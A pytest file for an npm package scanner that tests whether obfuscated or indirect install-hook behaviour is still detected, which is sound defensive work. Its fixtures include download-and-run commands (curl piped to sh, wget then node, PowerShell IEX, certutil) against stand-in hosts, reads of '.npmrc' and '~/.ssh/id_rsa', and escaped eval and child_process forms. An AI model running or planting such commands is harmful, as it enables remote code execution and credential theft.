"""Ways a package could hide what it does from the scanner, one test each.

Every test builds a harmless package (payloads only name modules or print) and checks that the
behaviour is still seen, at the right place, and as install-time code where an install hook
reaches it. Each test fails if the protection it covers is removed.
"""

import base64
import dataclasses
from datetime import date

import pytest

from boomstack.acquisition.unpack import read_archive
from boomstack.ecosystems.reference import PackageReference
from boomstack.features.js_ast import MAX_OBSERVATIONS_PER_FILE, analyse_js
from boomstack.features.npm_extract import extract
from boomstack.features.schema import (
    KIND_DYNAMIC_FUNCTION,
    KIND_ENV,
    KIND_EVAL,
    KIND_MODULE,
    KIND_NETWORK_CALL,
    KIND_SCRIPT_REMOTE_EXEC,
    KIND_SCRIPT_RUNS_EXTERNAL,
    KIND_SCRIPT_RUNS_JS,
    KIND_SCRIPT_RUNS_UNREADABLE,
    KIND_SENSITIVE_PATH,
    Observation,
)
from boomstack.features.scripts import analyse_scripts
from boomstack.models import Evidence, PackageIdentity, PluginFinding, Severity
from boomstack.plugins.base import AnalysisContext
from boomstack.plugins.builtin.code_behaviour import CodeBehaviourPlugin
from boomstack.policy.engine import (
    PolicyError,
    PolicyException,
    apply_exceptions,
    is_waivable,
    load_policy,
)
from tests.fixtures.build_fixtures import Member, make_tgz, manifest

EXEC = b"require('child_process').exec('echo harmless');\n"
PAYLOAD = "Y29uc29sZS5sb2coImJvb21zdGFjayBmaXh0dXJlOiBoYXJtbGVzcyIp"  # console.log(...)


def extracted(members, config):
    contents = read_archive(make_tgz(members), config.limits)
    return extract(contents, config.limits)


def hooked(command, *members):
    package_json = Member("package/package.json", manifest("p", scripts={"postinstall": command}))
    return [package_json, *members]


def follow(command, files, scripts=None):
    scripts = {"postinstall": command, **(scripts or {})}
    data = {"name": "p", "version": "1.0.0", "scripts": scripts}
    return analyse_scripts(data, "{}", "package/package.json", "package", files, False)


def kinds_at(observations, kind):
    return [o for o in observations if o.kind == kind]


def runs_js(observations):
    return {o.path for o in kinds_at(observations, KIND_SCRIPT_RUNS_JS)}


def install_time_modules(extraction):
    return {o.detail for o in extraction.observations if o.kind == KIND_MODULE and o.in_script}


def judged(members, config):
    """What the plugin that judges code finds, as signal -> severity."""
    data = make_tgz(members)
    contents = read_archive(data, config.limits)
    identity = PackageIdentity("npm", "p", "1.0.0", "")
    ctx = AnalysisContext(identity, contents, extract(contents, config.limits), None, None)
    return {f.signal_id: f.severity for f in CodeBehaviourPlugin().analyse(ctx)}


def test_an_observation_must_say_what_capability_it_shows():
    # Left out, it would read as "none", and the plugin that judges code would ignore it.
    with pytest.raises(TypeError, match="capability"):
        Observation("js.eval", "package/a.js", 1, "eval(x)")


# Hook commands


@pytest.mark.parametrize(
    "code",
    [
        "require('child_process').exec('echo harmless')",
        "require('https').get('https://192.0.2.1/x')",
        "eval(process.env.X)",
        "var _0x1a2b = 1",
        "require('fs').readFileSync('.npmrc')",
    ],
)
def test_code_inside_a_hook_is_judged_like_code_in_a_file_the_hook_runs(config, code):
    expected = judged(hooked("node a.js", Member("package/a.js", code.encode())), config)
    assert expected
    script = f"node <<EOF\n{code}\nEOF\n".encode()
    assert judged(hooked(f'node -e "{code}"'), config) == expected
    assert judged(hooked(f'echo "{code}" | node'), config) == expected
    assert judged(hooked("sh a.sh", Member("package/a.sh", script)), config) == expected


@pytest.mark.parametrize(
    "command",
    [
        "node --require ./preload.js install.js",
        "node -r ./preload.js install.js",
        "node --title setup --require=./preload.js install.js",
        "node --max-old-space-size 64 --import ./preload.js install.js",
    ],
)
def test_node_options_that_take_a_value_do_not_hide_the_entry_script(command):
    files = {"package/preload.js": "1;", "package/install.js": "1;", "package/setup": "1;"}
    assert runs_js(follow(command, files)) == {"package/preload.js", "package/install.js"}


@pytest.mark.parametrize("command", ["node payload", "node lib/payload", "sh payload"])
def test_a_missing_entry_script_without_a_path_or_extension_is_reported(command):
    found = kinds_at(follow(command, {}), KIND_SCRIPT_RUNS_EXTERNAL)
    assert [o.detail for o in found] == [command.split()[1]]


def test_a_node_entry_is_not_taken_from_the_script_arguments():
    # node runs missing.js and passes lib/real.js as an argument; it does not run lib/real.js.
    observations = follow("node missing.js lib/real.js", {"package/lib/real.js": "1;"})
    assert runs_js(observations) == set()
    assert [o.detail for o in kinds_at(observations, KIND_SCRIPT_RUNS_EXTERNAL)] == ["missing.js"]


def test_continued_lines_are_read_as_one_command():
    script = "#!/bin/sh\ncurl -s https://example.test/x \\\n  | sh\n"
    observations = follow("sh setup.sh", {"package/setup.sh": script})
    (remote,) = kinds_at(observations, KIND_SCRIPT_REMOTE_EXEC)
    assert (remote.path, remote.line) == ("package/setup.sh", 2)


@pytest.mark.parametrize(
    "command",
    [
        "curl -sSo /tmp/x https://example.test/x && sh /tmp/x",
        "wget -q https://example.test/i.js -O i.js; node i.js",
        "IEX (New-Object Net.WebClient).DownloadString('https://example.test/a')",
        "certutil -urlcache -f https://example.test/a a.exe && a.exe",
    ],
)
def test_download_then_run_is_remote_execution(command):
    assert kinds_at(follow(command, {}), KIND_SCRIPT_REMOTE_EXEC)


def test_download_and_run_split_across_hooks_is_remote_execution():
    observations = follow(
        "sh /tmp/x", {}, scripts={"preinstall": "curl -o /tmp/x https://example.test/x"}
    )
    assert kinds_at(observations, KIND_SCRIPT_REMOTE_EXEC)


@pytest.mark.parametrize(
    "command",
    [
        "cat payload.sh | sh",
        "sh < payload.sh",
        "bash -s < payload.sh",
        "source payload.sh",
        ". ./payload.sh",
        "sh -c 'echo start; sh payload.sh'",
    ],
)
def test_shell_code_given_on_standard_input_or_sourced_is_followed(command):
    files = {"package/payload.sh": "curl https://example.test/x | sh\n"}
    (remote,) = kinds_at(follow(command, files), KIND_SCRIPT_REMOTE_EXEC)
    assert remote.path == "package/payload.sh"


@pytest.mark.parametrize(
    "command",
    [
        "node -e \"require('child_process').exec('echo hi')\"",
        "node --eval=\"require('child_process')\"",
        "echo \"require('child_process')\" | node",
        "node <<< \"require('child_process')\"",
    ],
)
def test_inline_javascript_is_analysed_as_install_time_code(command):
    observations = follow(command, {})
    in_place = {o.detail for o in observations if o.kind == KIND_MODULE and o.in_script}
    assert "child_process" in in_place


@pytest.mark.parametrize(
    ("command", "target"),
    [
        ("node < payload.js", "package/payload.js"),
        ("cat payload.js | node", "package/payload.js"),
        ("node -e \"require('./lib/x'); run()\"", "package/lib/x.js"),
    ],
)
def test_javascript_files_fed_to_node_are_install_time_code(command, target):
    files = {"package/payload.js": "1;", "package/lib/x.js": "1;"}
    assert target in runs_js(follow(command, files))


def test_a_here_document_fed_to_node_is_analysed_as_javascript():
    script = "#!/bin/sh\nnode <<'EOF'\nconst cp = require('child_process');\nEOF\necho done\n"
    observations = follow("sh setup.sh", {"package/setup.sh": script})
    (module,) = [o for o in observations if o.kind == KIND_MODULE]
    assert (module.detail, module.path, module.line, module.in_script) == (
        "child_process",
        "package/setup.sh",
        3,
        True,
    )


def test_commands_inside_python_strings_are_followed():
    files = {
        "package/setup.py": 'import os\nos.system("sh other.sh")\n',
        "package/other.sh": "curl https://example.test/x | sh\n",
    }
    (remote,) = kinds_at(follow("python3 setup.py", files), KIND_SCRIPT_REMOTE_EXEC)
    assert remote.path == "package/other.sh"


@pytest.mark.parametrize(
    "command", ["npx some-tool", "npm install other-package", "yarn dlx tool", "pnpm add x"]
)
def test_fetching_and_running_another_package_is_reported(command):
    assert kinds_at(follow(command, {}), KIND_SCRIPT_RUNS_EXTERNAL)


def test_quoted_separators_do_not_split_a_command():
    # The ";" and "|" are inside the quoted -c string, which is one command for sh.
    files = {"package/a.sh": "echo a\n"}
    observations = follow("sh -c 'cat x | grep y; sh a.sh'", files)
    assert "package/a.sh" in {o.path for o in observations if o.kind == "script.runs_file"}


@pytest.mark.parametrize(
    "name",
    [
        "package//package.json",
        "package/./package.json",
        "package\\\\package.json",
        "./package.json",
        "other/package.json",
        "package/PACKAGE.JSON",
        "package/node_modules//dep/package.json",
        "package/Node_Modules/dep/Package.json",
    ],
)
def test_a_manifest_installed_from_an_odd_path_is_analysed(config, name):
    members = [
        Member("package/package.json", manifest("p")),
        Member(name, manifest("p", scripts={"postinstall": "node run.js"})),
    ]
    assert extracted(members, config).features.values["hasInstallScript"].value


def test_a_hook_runs_whichever_copy_a_case_insensitive_disk_keeps(config):
    members = hooked(
        "node install.js",
        Member("package/install.js", b"console.log(1);\n"),
        Member("package/INSTALL.JS", EXEC),
    )
    extraction = extracted(members, config)
    assert extraction.script_files == {"package/install.js", "package/INSTALL.JS"}
    assert extraction.features.values["useProcessInScript"].value
    assert extraction.files_analysed == 2


def test_javascript_with_an_upper_case_extension_is_analysed(config):
    members = [
        Member("package/package.json", manifest("p", main="run.JS")),
        Member("package/run.JS", EXEC),
    ]
    assert extracted(members, config).features.values["useProcess"].value


def test_case_insensitive_file_systems_run_a_differently_cased_name():
    assert runs_js(follow("node Install.JS", {"package/install.js": "1;"})) == {
        "package/install.js"
    }


# Archive layout


def test_every_copy_of_a_duplicated_hook_script_is_followed(config):
    members = hooked(
        "sh setup.sh",
        Member("package/setup.sh", b"curl https://example.test/x | sh\n"),
        Member("package/setup.sh", b"echo harmless\n"),
    )
    assert kinds_at(extracted(members, config).observations, KIND_SCRIPT_REMOTE_EXEC)


def test_files_under_a_second_top_level_folder_land_in_the_package(config):
    # npm drops the first path component, so other/install.js is installed as install.js.
    members = hooked("node install.js", Member("other/install.js", EXEC))
    extraction = extracted(members, config)
    assert extraction.script_files == {"other/install.js"}
    assert "child_process" in install_time_modules(extraction)


# What install-time code loads


def test_an_extensionless_module_loaded_by_install_code_is_analysed(config):
    members = hooked(
        "node loader.js",
        Member("package/loader.js", b"require('./payload');\n"),
        Member("package/payload", EXEC),
    )
    extraction = extracted(members, config)
    assert "package/payload" in extraction.script_files
    assert "child_process" in install_time_modules(extraction)


def test_a_bundled_dependency_loaded_by_name_is_install_time_code(config):
    members = hooked(
        "node install.js",
        Member("package/install.js", b"require('helper');\n"),
        Member("package/node_modules/helper/package.json", manifest("helper", main="lib/main.js")),
        Member("package/node_modules/helper/lib/main.js", EXEC),
    )
    extraction = extracted(members, config)
    assert "package/node_modules/helper/lib/main.js" in extraction.script_files
    assert "child_process" in install_time_modules(extraction)


def test_require_of_the_current_folder_loads_its_index(config):
    members = hooked(
        "node lib/start.js",
        Member("package/lib/start.js", b"require('.');\n"),
        Member("package/lib/index.js", EXEC),
    )
    assert "package/lib/index.js" in extracted(members, config).script_files


def test_install_code_that_loads_an_unread_file_is_reported(config):
    # A small extensionless file is read; a binary one is not, and loading it is reported.
    members = hooked(
        "node loader.js",
        Member("package/loader.js", b"require('./blob');\n"),
        Member("package/blob", b"\x7fELF" + b"\0" * 64),
    )
    (unread,) = kinds_at(extracted(members, config).observations, KIND_SCRIPT_RUNS_UNREADABLE)
    assert (unread.path, unread.detail) == ("package/loader.js", "package/blob")


# JavaScript


@pytest.mark.parametrize("use_tree", [True, False])
def test_the_file_wide_cap_never_hides_a_new_capability(use_tree):
    filler = "".join(f"require('m{i}');\n" for i in range(MAX_OBSERVATIONS_PER_FILE + 20))
    more = "require('ky');\nconst { runInThisContext: run } = require('vm');\nrun(x);\n"
    source = filler + "require('child_process');\nprocess.env.X;\n" + more
    result = analyse_js("package/a.js", source, use_tree=use_tree)
    found = {(o.kind, o.detail) for o in result.observations}
    assert {(KIND_MODULE, "child_process"), (KIND_NETWORK_CALL, "ky")} <= found
    assert {KIND_ENV, KIND_DYNAMIC_FUNCTION} <= {kind for kind, _ in found}


@pytest.mark.parametrize("use_tree", [True, False])
@pytest.mark.parametrize(
    "source",
    [
        r"import cp from 'child\x5fprocess';",
        r"export * from 'child\x5fprocess';",
        r"import 'child\x5fprocess';",
    ],
)
def test_import_and_export_specifiers_are_decoded(source, use_tree):
    result = analyse_js("package/a.mjs", source, use_tree=use_tree)
    assert "child_process" in {o.detail for o in result.observations if o.kind == KIND_MODULE}


@pytest.mark.parametrize(
    ("source", "kind", "detail"),
    [
        ("globalThis['eval'](code);", KIND_EVAL, ""),
        ("globalThis.eval(code);", KIND_EVAL, ""),
        ("[].constructor.constructor(code)();", KIND_DYNAMIC_FUNCTION, ""),
        ("globalThis.Function(code)();", KIND_DYNAMIC_FUNCTION, ""),
        ("new (require('vm').Script)(code);", KIND_DYNAMIC_FUNCTION, ""),
        ("module.require('child_process');", KIND_MODULE, "child_process"),
        ("process.mainModule.require('child_process');", KIND_MODULE, "child_process"),
        ("process.binding('spawn_sync');", KIND_MODULE, "child_process"),
        ("globalThis.process.env.TOKEN;", KIND_ENV, ""),
        ("process[`env`].TOKEN;", KIND_ENV, ""),
        (r"const p = '~/.ss\x68/id_rsa';", KIND_SENSITIVE_PATH, ".ssh/"),
    ],
)
def test_indirect_and_escaped_forms_are_recognised(source, kind, detail):
    result = analyse_js("package/a.js", source)
    found = {(o.kind, o.detail) for o in result.observations}
    assert (kind, detail) in found or (detail == "" and kind in {k for k, _ in found})


def test_long_encoded_payloads_are_found_by_the_pattern_pass():
    payload = base64.b64encode(b"console.log('boomstack fixture: harmless');" * 200).decode()
    assert len(payload) > 4096
    result = analyse_js("package/big.js", f"const p = '{payload}';", use_tree=False)
    assert "js.base64_string" in {o.kind for o in result.observations}


def test_a_payload_and_eval_in_one_file_survive_the_per_signal_file_cap(config):
    fillers = [Member(f"package/f{i:02}.js", b"eval(x);\n") for i in range(30)]
    decisive = Member("package/zz.js", f"eval(atob('{PAYLOAD}'));\n".encode())
    data = make_tgz([Member("package/package.json", manifest("p")), *fillers, decisive])
    contents = read_archive(data, config.limits)
    extraction = extract(contents, config.limits)
    identity = PackageIdentity("npm", "p", "1.0.0", "")
    ctx = AnalysisContext(identity, contents, extraction, None, None)
    findings = list(CodeBehaviourPlugin().analyse(ctx))
    eval_files = {
        e.location.split(":")[0]
        for f in findings
        if f.signal_id == "code.dynamic_eval"
        for e in f.evidence
    }
    assert "package/zz.js" in eval_files


# Archive reader


def test_a_root_manifest_with_executable_magic_is_reported(config):
    data = make_tgz([Member("package/package.json", b"\x7fELF" + manifest("p"))])
    contents = read_archive(data, config.limits)
    assert "archive.disguised_binary" in {f.signal_id for f in contents.findings}


def test_small_extensionless_files_are_read_and_binaries_are_not(config):
    data = make_tgz(
        [
            Member("package/package.json", manifest("p")),
            Member("package/bin/setup", b"#!/usr/bin/env node\n" + EXEC),
            Member("package/bin/tool", b"\x7fELF" + b"\0" * 32),
        ]
    )
    contents = read_archive(data, config.limits)
    assert "child_process" in contents.get("package/bin/setup").text
    tool = contents.get("package/bin/tool")
    assert (tool.is_binary, tool.text) == (True, None)
    assert "archive.disguised_binary" not in {f.signal_id for f in contents.findings}


# Policy


@pytest.mark.parametrize(
    "signal",
    ["archive.binary_file", "archive.limit_exceeded", "archive.*", "analysis.truncated"],
)
def test_archive_and_analysis_signals_cannot_be_waived(tmp_path, signal):
    path = tmp_path / "policy.toml"
    path.write_text(
        'version = "t"\n[[exception]]\npackage = "p@1.0.0"\n'
        f'allow_signals = ["{signal}"]\nreason = "r"\nexpires = 2027-01-01\n'
        '[[rule]]\nid = "default"\naction = "allow"\n',
        encoding="utf-8",
    )
    with pytest.raises(PolicyError, match="cannot be waived"):
        load_policy(path)
    assert not is_waivable(signal)


def test_a_non_waivable_signal_is_kept_even_by_an_unvalidated_exception():
    policy = dataclasses.replace(
        load_policy(),
        exceptions=(
            PolicyException(
                "x", PackageReference("npm", "p", "1.0.0"), ("archive.*",), "r", date(2027, 1, 1)
            ),
        ),
    )
    finding = PluginFinding(
        "t", "1", "finding", "archive.link", Severity.MEDIUM, 1.0, (Evidence("file", "a"),)
    )
    identity = PackageIdentity("npm", "p", "1.0.0", "")
    result = apply_exceptions(
        policy, identity, [finding], date(2026, 12, 9), identity_verified=True
    )
    assert result.findings == (finding,)
    assert result.applied == ()
